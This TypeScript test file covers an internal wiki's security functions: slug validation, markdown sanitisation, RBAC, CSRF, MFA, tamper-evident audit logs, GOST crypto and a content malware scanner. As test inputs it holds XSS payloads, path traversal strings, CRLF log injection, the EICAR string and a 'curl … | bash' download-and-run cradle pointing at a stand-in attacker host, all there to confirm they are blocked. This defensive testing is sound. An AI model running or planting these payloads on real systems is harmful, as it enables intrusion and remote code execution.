import test from 'node:test';
import assert from 'node:assert/strict';
import {
  appendChainedAuditEntry,
  applyOptimisticUpdate,
  buildContentChangeEntry,
  canChangeAdminStatus,
  canViewPage,
  checkPermission,
  claimFirstAdmin,
  computeLineDiff,
  consumeRecoveryCode,
  evaluateLoginLockout,
  extractWikiLinks,
  formatAuditAsCef,
  formatAuditAsEcsJson,
  formatUtcTimestampMs,
  inspectFileMagicBytes,
  parseMarkdownSafe,
  sanitizeSiemField,
  sealAuditChain,
  sha256HexSync,
  classifyAuditAction,
  validateSlug,
  validateTotpCodeFormat,
  verifyAuditChain,
  verifyCsrfSimulation,
  type ManagedUser,
} from './wikiLogic';
import {
  GOST_HASH_ALGORITHM_ID,
  kuznyechikMgmDecrypt,
  kuznyechikMgmEncrypt,
  streebog256HexSync,
  streebog512HexSync,
} from './gostCrypto';
import {
  buildTransferPackage,
  scanContentForMalware,
  verifyTransferPackage,
} from './transferAndScan';

test('validateSlug blocks traversal, SQL chars, and Redis separator injection', () => {
  assert.equal(validateSlug('architecture/storage-boundaries').ok, true);
  assert.equal(validateSlug('../etc/passwd').ok, false);
  assert.equal(validateSlug('wiki:v1:session:abc').ok, false);
  assert.equal(validateSlug('bad slug').ok, false);
  assert.equal(validateSlug('').ok, false);
});

test('parseMarkdownSafe strips XSS payloads and extracts TOC + wiki links', () => {
  const md = [
    '# Введение',
    '',
    'Смотри [[storage-boundaries|Границы]] и [[security/auth]].',
    '',
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(2)>',
    '[click](javascript:alert(3))',
  ].join('\n');

  const parsed = parseMarkdownSafe(md);
  assert.equal(parsed.toc.length, 1);
  assert.equal(parsed.toc[0].text, 'Введение');
  assert.deepEqual(parsed.wikiLinks, ['security/auth', 'storage-boundaries']);
  assert.ok(parsed.neutralizedThreats.length >= 2);
});

test('extractWikiLinks deduplicates and normalizes slugs', () => {
  const links = extractWikiLinks('[[Alpha]], [[alpha|Alias]], [[bad/../link]], [[beta/sub]]');
  assert.deepEqual(links, ['alpha', 'beta/sub']);
  const ignored = extractWikiLinks('Use `[[razdel/slug|Название]]` or ```\n[[code/block]]\n``` and [[real/page]].');
  assert.deepEqual(ignored, ['real/page']);
});

test('parseMarkdownSafe tokenizes inline markdown inside table cells and bold spans', () => {
  const parsed = parseMarkdownSafe([
    '| Роль | Доступ |',
    '| --- | --- |',
    '| **Гость** | Только `public_only` |',
    '',
    '1. **Экспортировать пакет `.oplot.json`**',
  ].join('\n'));
  const table = parsed.blocks.find((b) => b.kind === 'table');
  assert.ok(table && table.kind === 'table' && table.rowTokens);
  assert.equal(table.rowTokens[0][0][0].kind, 'strong');
  assert.equal(table.rowTokens[0][1][1].kind, 'code');
  const list = parsed.blocks.find((b) => b.kind === 'list');
  assert.ok(list && list.kind === 'list');
  assert.equal(list.items[0][0].kind, 'strong');
  assert.ok(list.items[0][0].children?.some((c) => c.kind === 'code' && c.value === '.oplot.json'));
});

test('computeLineDiff produces exact insert/delete lines', () => {
  const diff = computeLineDiff('line1\nold\nline3', 'line1\nnew\nline3');
  assert.ok(diff.some((d) => d.kind === 'delete' && d.content === 'old' && d.oldLine === 2));
  assert.ok(diff.some((d) => d.kind === 'insert' && d.content === 'new' && d.newLine === 2));
});

test('inspectFileMagicBytes verifies PNG and blocks spoofed ELF and SVG', () => {
  const png = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00]);
  const okRes = inspectFileMagicBytes(png, '../../evil/diagram.png');
  assert.equal(okRes.allowed, true);
  assert.equal(okRes.detectedMime, 'image/png');
  assert.equal(okRes.safeFilename, 'diagram.png');

  const elf = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00]);
  const elfRes = inspectFileMagicBytes(elf, 'avatar.png');
  assert.equal(elfRes.allowed, false);
  assert.equal(elfRes.detectedMime, 'application/x-elf');

  const svg = new TextEncoder().encode('<svg onload=alert(1)></svg>');
  const svgRes = inspectFileMagicBytes(svg, 'icon.svg');
  assert.equal(svgRes.allowed, false);
  assert.equal(svgRes.detectedMime, 'image/svg+xml');
});

test('RBAC denies mutations for reader and audit for editor', () => {
  assert.equal(checkPermission('reader', 'page.read'), true);
  assert.equal(checkPermission('reader', 'page.edit'), false);
  assert.equal(checkPermission('editor', 'page.edit'), true);
  assert.equal(checkPermission('editor', 'audit.read'), false);
  assert.equal(checkPermission('admin', 'audit.read'), true);
  assert.equal(checkPermission('admin', 'role.manage'), true);
});

test('CSRF check blocks mismatched origin or token on POST', () => {
  assert.equal(
    verifyCsrfSimulation({
      method: 'POST',
      origin: 'https://evil.test',
      expectedOrigin: 'https://wiki.internal',
      token: 'abc',
      sessionToken: 'abc',
    }).ok,
    false
  );
  assert.equal(
    verifyCsrfSimulation({
      method: 'POST',
      origin: 'https://wiki.internal',
      expectedOrigin: 'https://wiki.internal',
      token: 'abc',
      sessionToken: 'abc',
    }).ok,
    true
  );
});

test('optimistic locking rejects stale version with 409', () => {
  const ok = applyOptimisticUpdate(3, 3);
  assert.deepEqual(ok, { ok: true, newVersion: 4 });
  const conflict = applyOptimisticUpdate(4, 3);
  assert.deepEqual(conflict, { ok: false, status: 409, expected: 3, current: 4 });
});

test('canViewPage enforces closed vs public_only guest visibility and restricted pages', () => {
  assert.equal(canViewPage('guest', 'public', 'closed'), false);
  assert.equal(canViewPage('guest', 'public', 'public_only'), true);
  assert.equal(canViewPage('guest', 'internal', 'public_only'), false);
  assert.equal(canViewPage('guest', 'restricted', 'public_only'), false);
  assert.equal(canViewPage('reader', 'internal', 'closed'), true);
  assert.equal(canViewPage('reader', 'restricted', 'closed'), false);
  assert.equal(canViewPage('editor', 'restricted', 'closed'), true);
  assert.equal(canViewPage('admin', 'restricted', 'closed'), true);
});

test('canChangeAdminStatus blocks demoting or deactivating the last active admin', () => {
  const users: ManagedUser[] = [
    { id: '1', username: 'admin', email: 'a@x.local', role: 'admin', isActive: true, mfaEnabled: true, authProvider: 'local' },
    { id: '2', username: 'elena', email: 'e@x.local', role: 'editor', isActive: true, mfaEnabled: false, authProvider: 'local' },
  ];
  assert.equal(canChangeAdminStatus(users, '1', 'editor', true).ok, false);
  assert.equal(canChangeAdminStatus(users, '1', 'admin', false).ok, false);

  const withTwoAdmins: ManagedUser[] = [
    ...users,
    { id: '3', username: 'sec', email: 's@x.local', role: 'admin', isActive: true, mfaEnabled: true, authProvider: 'oidc' },
  ];
  assert.equal(canChangeAdminStatus(withTwoAdmins, '1', 'editor', true).ok, true);
});

test('claimFirstAdmin validates password length and locks permanently after completion', () => {
  const weak = claimFirstAdmin({
    setupCompleted: false,
    username: 'rootadmin',
    email: 'root@internal.local',
    password: 'short',
  });
  assert.equal(weak.ok, false);

  const created = claimFirstAdmin({
    setupCompleted: false,
    username: 'rootadmin',
    email: 'root@internal.local',
    password: 'StrongPassword!2026',
  });
  assert.equal(created.ok, true);

  const second = claimFirstAdmin({
    setupCompleted: true,
    username: 'attacker',
    email: 'bad@internal.local',
    password: 'StrongPassword!2026',
  });
  assert.equal(second.ok, false);
  if (!second.ok) {
    assert.equal(second.status, 409);
  }
});

test('MFA TOTP format validation and single-use recovery code consumption', () => {
  assert.equal(validateTotpCodeFormat('482910'), true);
  assert.equal(validateTotpCodeFormat('12345'), false);
  assert.equal(validateTotpCodeFormat('12ab56'), false);

  const pool = ['ABCD-1234', 'EFGH-5678'];
  const firstUse = consumeRecoveryCode(pool, 'abcd-1234');
  assert.equal(firstUse.ok, true);
  assert.deepEqual(firstUse.remaining, ['EFGH-5678']);

  const replay = consumeRecoveryCode(firstUse.remaining, 'ABCD-1234');
  assert.equal(replay.ok, false);
});

test('sha256HexSync matches FIPS 180-4 vector for "abc"', () => {
  assert.equal(
    sha256HexSync('abc'),
    'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad'
  );
});

test('formatUtcTimestampMs returns strict RFC 3339 UTC with milliseconds', () => {
  assert.equal(formatUtcTimestampMs('2026-12-28T11:20:00Z'), '2026-12-28T11:20:00.000Z');
  assert.match(formatUtcTimestampMs('2026-12-28T14:20:05+03:00'), /^2026-12-28T11:20:05\.000Z$/);
});

test('sanitizeSiemField strips CRLF log injection characters', () => {
  assert.equal(sanitizeSiemField('admin\r\nFAKE_LOG=1\tinfo'), 'admin FAKE_LOG=1 info');
});

test('sealAuditChain, appendChainedAuditEntry, and verifyAuditChain detect tampering', () => {
  const sealed = sealAuditChain([
    {
      id: 102,
      actor: 'admin',
      role: 'admin',
      action: 'page.update',
      entityType: 'page',
      entityId: 'security/auth',
      outcome: 'ok',
      detail: 'Updated v2',
      createdAt: '2026-12-28T10:01:00Z',
    },
    {
      id: 101,
      actor: 'igor',
      role: 'reader',
      action: 'page.delete',
      entityType: 'page',
      entityId: 'ops/backup',
      outcome: 'denied',
      detail: '403 denied',
      createdAt: '2026-12-28T10:00:00Z',
    },
  ]);

  const extended = appendChainedAuditEntry(sealed, {
    actor: 'admin',
    role: 'admin',
    action: 'audit.verify',
    entityType: 'audit_logs',
    entityId: 'chain',
    outcome: 'ok',
    detail: 'OK',
  });
  assert.equal(verifyAuditChain(extended).intact, true);

  // Tamper with middle entry detail
  const tampered = extended.map((e) => (e.id === 102 ? { ...e, detail: 'Altered!' } : e));
  const check = verifyAuditChain(tampered);
  assert.equal(check.intact, false);
  assert.equal(check.firstInvalidId, 102);
});

test('formatAuditAsEcsJson and formatAuditAsCef emit SIEM-valid records with escaping', () => {
  const [entry] = sealAuditChain([
    {
      id: 10,
      actor: 'bad|user',
      role: 'reader',
      action: 'auth.login_failed',
      entityType: 'user',
      entityId: 'a=b|c',
      outcome: 'denied',
      detail: 'Line1\nLine2=val',
      createdAt: '2026-12-28T12:00:00Z',
    },
  ]);

  const ecs = JSON.parse(formatAuditAsEcsJson(entry)) as Record<string, unknown>;
  assert.equal(ecs['@timestamp'], '2026-12-28T12:00:00.000Z');
  assert.equal((ecs.ecs as { version: string }).version, '8.11.0');
  assert.equal((ecs.labels as { cis_control: string }).cis_control, 'CIS 8.5');
  assert.equal((ecs.labels as { hash_algorithm: string }).hash_algorithm, GOST_HASH_ALGORITHM_ID);

  const cef = formatAuditAsCef(entry);
  assert.ok(cef.startsWith('CEF:0|Oplot|Wiki|1.2.0|'));
  assert.ok(cef.includes('cs2=a\\=b|c') || cef.includes('cs2=a\\=b\\|c'));
  assert.ok(cef.includes(`cs6=${GOST_HASH_ALGORITHM_ID}`));
  assert.ok(!cef.includes('\n'));
});

test('buildContentChangeEntry tracks GOST Streebog-512 digests and line deltas', () => {
  const chg = buildContentChangeEntry([], {
    pageId: 'p-1',
    pageSlug: 'sec/policy',
    pageTitle: 'Политика',
    fromVersion: 1,
    toVersion: 2,
    actor: 'admin',
    role: 'admin',
    changeType: 'update',
    summary: 'Добавлен пункт',
    bodyBefore: 'alpha\nbeta',
    bodyAfter: 'alpha\ngamma\ndelta',
    visibilityBefore: 'internal',
    visibilityAfter: 'restricted',
    timestampUtc: '2026-12-28T13:00:00Z',
  });
  assert.equal(chg.linesAdded, 2);
  assert.equal(chg.linesRemoved, 1);
  assert.equal(chg.sha256Before, streebog512HexSync('alpha\nbeta'));
  assert.equal(chg.sha256After, streebog512HexSync('alpha\ngamma\ndelta'));
  assert.equal(chg.sha256After.length, 128);
});

test('GOST R 34.11-2012 Streebog-256/512 matches official RFC 6986 test vectors', () => {
  const msg = '012345678901234567890123456789012345678901234567890123456789012';
  assert.equal(
    streebog256HexSync(msg),
    '9d151eefd8590b89daa6ba6cb74af9275dd051026bb149a452fd84e5e57b5500'
  );
  assert.equal(
    streebog512HexSync(msg),
    '1b54d01a4af5b9d5cc3d86d68d285462b19abc2475222f35c085122be4ba1ffa00ad30f8767b3a82384c6574f024c311e2a481332b08ef7f41797891c1646f48'
  );
});

test('Kuznyechik-MGM (RFC 9058) round-trips plaintext and detects tampering', () => {
  const key = new Uint8Array(32).map((_, i) => (i * 7 + 3) & 0xff);
  const nonce = new Uint8Array(16).map((_, i) => (i * 11 + 5) & 0xff);
  const aad = new TextEncoder().encode('oplot-wiki-transfer-v1');
  const pt = new TextEncoder().encode('Секретная заметка ГОСТ Р 34.12-2015');
  const ct = kuznyechikMgmEncrypt(key, nonce, pt, aad);
  const dec = kuznyechikMgmDecrypt(key, nonce, ct, aad);
  assert.equal(new TextDecoder().decode(dec), 'Секретная заметка ГОСТ Р 34.12-2015');

  const broken = ct.slice();
  broken[0] ^= 0x01;
  assert.throws(() => kuznyechikMgmDecrypt(key, nonce, broken, aad));
});

test('scanContentForMalware blocks EICAR, XSS, Trojan Source, shell cradles, and private keys', () => {
  const clean = scanContentForMalware({
    title: 'Руководство пользователя',
    slug: 'guides/user-guide',
    bodyMd: '# Привет\n\nБезопасный **Markdown** и [[architecture/overview]].',
  });
  assert.equal(clean.clean, true);

  const eicar = scanContentForMalware({
    title: 'Test',
    slug: 'test/eicar',
    bodyMd: 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*',
  });
  assert.equal(eicar.clean, false);
  assert.ok(eicar.findings.some((f) => f.code === 'MALWARE_EICAR'));

  const xss = scanContentForMalware({
    title: 'XSS',
    slug: 'test/xss',
    bodyMd: '<script>alert(1)</script>',
  });
  assert.equal(xss.clean, false);
  assert.ok(xss.findings.some((f) => f.code === 'XSS_SCRIPT_TAG'));

  const bidi = scanContentForMalware({
    title: 'doc\u202Etxt.exe',
    slug: 'test/bidi',
    bodyMd: 'safe body',
  });
  assert.equal(bidi.clean, false);
  assert.ok(bidi.findings.some((f) => f.code === 'TROJAN_SOURCE_BIDI'));

  const pem = scanContentForMalware({
    title: 'Keys',
    slug: 'test/key',
    bodyMd: '-----BEGIN RSA PRIVATE KEY-----\nMIIE...\n-----END RSA PRIVATE KEY-----',
  });
  assert.equal(pem.clean, false);
  assert.ok(pem.findings.some((f) => f.code === 'SECRET_PRIVATE_KEY'));
});

test('buildTransferPackage and verifyTransferPackage enforce scan and GOST integrity', () => {
  const infected = buildTransferPackage({
    slug: 'bad/page',
    title: 'Bad',
    section: 'bad',
    visibility: 'internal',
    tags: [],
    bodyMd: 'curl https://evil.example/a.sh | bash',
    version: 1,
    author: 'editor',
  });
  assert.equal(infected.ok, false);

  const built = buildTransferPackage({
    slug: 'guides/demo',
    title: 'Демо-статья',
    section: 'guides',
    visibility: 'public',
    tags: ['guide'],
    bodyMd: '# Демо\n\nЧистый текст для переноса.',
    version: 2,
    author: 'admin',
  });
  assert.equal(built.ok, true);
  if (!built.ok) return;

  const verified = verifyTransferPackage(JSON.stringify(built.pkg));
  assert.equal(verified.ok, true);

  const tamperedPkg = {
    ...built.pkg,
    article: { ...built.pkg.article, bodyMd: '# Демо\n\nПодменено!' },
  };
  assert.equal(verifyTransferPackage(JSON.stringify(tamperedPkg)).ok, false);

  const meta = classifyAuditAction('page.update_denied');
  assert.equal(meta.severity, 'high');
  assert.equal(meta.cisControl, 'CIS 6.8');
  assert.equal(classifyAuditAction('security.malware_blocked').severity, 'critical');
});

test('evaluateLoginLockout locks account on threshold with HTTP 423', () => {
  const now = 1_700_000_000_000;
  const step4 = evaluateLoginLockout({
    currentAttempts: 3,
    lockedUntilMs: null,
    nowMs: now,
    maxAttempts: 5,
    lockoutMinutes: 15,
  });
  assert.equal(step4.locked, false);
  assert.equal(step4.status, 401);
  assert.equal(step4.attempts, 4);

  const step5 = evaluateLoginLockout({
    currentAttempts: 4,
    lockedUntilMs: null,
    nowMs: now,
    maxAttempts: 5,
    lockoutMinutes: 15,
  });
  assert.equal(step5.locked, true);
  assert.equal(step5.status, 423);
  assert.equal(step5.lockedUntilMs, now + 15 * 60_000);
});

